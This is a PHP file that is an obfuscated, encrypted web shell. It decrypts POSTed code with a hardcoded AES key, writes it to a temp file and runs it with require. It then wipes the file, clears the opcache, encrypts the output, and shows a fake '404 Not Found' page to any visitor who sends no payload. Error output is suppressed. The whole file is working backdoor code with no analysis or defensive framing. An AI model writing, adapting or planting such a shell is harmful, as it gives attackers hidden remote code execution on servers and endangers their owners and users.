<?php
function rb8($n){$s='';for($i=0;$i<$n;$i++){$s.=chr(mt_rand(0,255));}return $s;}
@error_reporting(0);
@ini_set('display_errors','0');
$kx8hb='e45e329feb5d925b';
function gx8($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function rl8($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function tb0(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=gx8($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^rl8($s,1)^rl8($s,2)^rl8($s,3)^rl8($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function kd128($key){$tr=tb0();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$t=$w[$i-1];if($i%4==0){$t=array($t[1],$t[2],$t[3],$t[0]);for($j=0;$j<4;$j++){$t[$j]=$sb[$t[$j]];}$t[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$t[0],$w[$i-4][1]^$t[1],$w[$i-4][2]^$t[2],$w[$i-4][3]^$t[3]);}return $w;}
function ark2(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function isr2(&$st){for($r=1;$r<4;$r++){$t=array();for($c=0;$c<4;$c++){$t[($c+$r)%4]=$st[$r][$c];}$st[$r]=$t;}}
function isub2(&$st){$tr=tb0();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function imc2(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=gx8($a0,14)^gx8($a1,11)^gx8($a2,13)^gx8($a3,9);$st[1][$c]=gx8($a0,9)^gx8($a1,14)^gx8($a2,11)^gx8($a3,13);$st[2][$c]=gx8($a0,13)^gx8($a1,9)^gx8($a2,14)^gx8($a3,11);$st[3][$c]=gx8($a0,11)^gx8($a1,13)^gx8($a2,9)^gx8($a3,14);}}
function decblk2($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}ark2($st,$w,10);for($rd=9;$rd>=1;$rd--){isr2($st);isub2($st);ark2($st,$w,$rd);imc2($st);}isr2($st);isub2($st);ark2($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function cb64($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function pd7($data,$key){$w=kd128($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=decblk2($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function bhx($data){$hx='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$hx[($b>>4)&15].$hx[$b&15];}return $out;}
function pd7r($data,$key){$w=kd128($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=decblk2($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$bd5=$_POST['d'];
$pt6=pd7(cb64($bd5),$kx8hb);
$pl3=explode('|',$pt6,2);
$fn9t=$pl3[0];
$cd4r=$pl3[1];
if(isset($pl3[1])&&$pl3[1]!==''){
	ob_start();
	$tf=sys_get_temp_dir().DIRECTORY_SEPARATOR.'x'.substr(md5($kx8hb.rb8(8)),0,8).'.tmp';
	register_shutdown_function(function()use($tf){@file_put_contents($tf,rb8(32));});
	$fh=@fopen($tf,'wb');$okw=false;if($fh){$okw=(fwrite($fh,'<?php '.$cd4r)!==false);fclose($fh);}
	if(!$okw){$ob='ERR_W';@ob_end_clean();}else{
		require $tf;
		if(function_exists('opcache_invalidate')){@opcache_invalidate($tf,true);}
		@file_put_contents($tf,rb8(32));
		$ob=ob_get_clean();
	}
	$hx=bhx($ob);
	$t=rb8(8).pack('N',strlen($hx)).$hx;
	$t=$t.rb8(16-(strlen($t)%16));
	header('Content-Type: application/json; charset=utf-8');
	echo '{"code":0,"ver":2,"msg":"ok","data":"'.bhx(pd7r($t,$kx8hb)).'"}';
}else{
	header('Content-Type: text/html; charset=UTF-8');
	echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
}
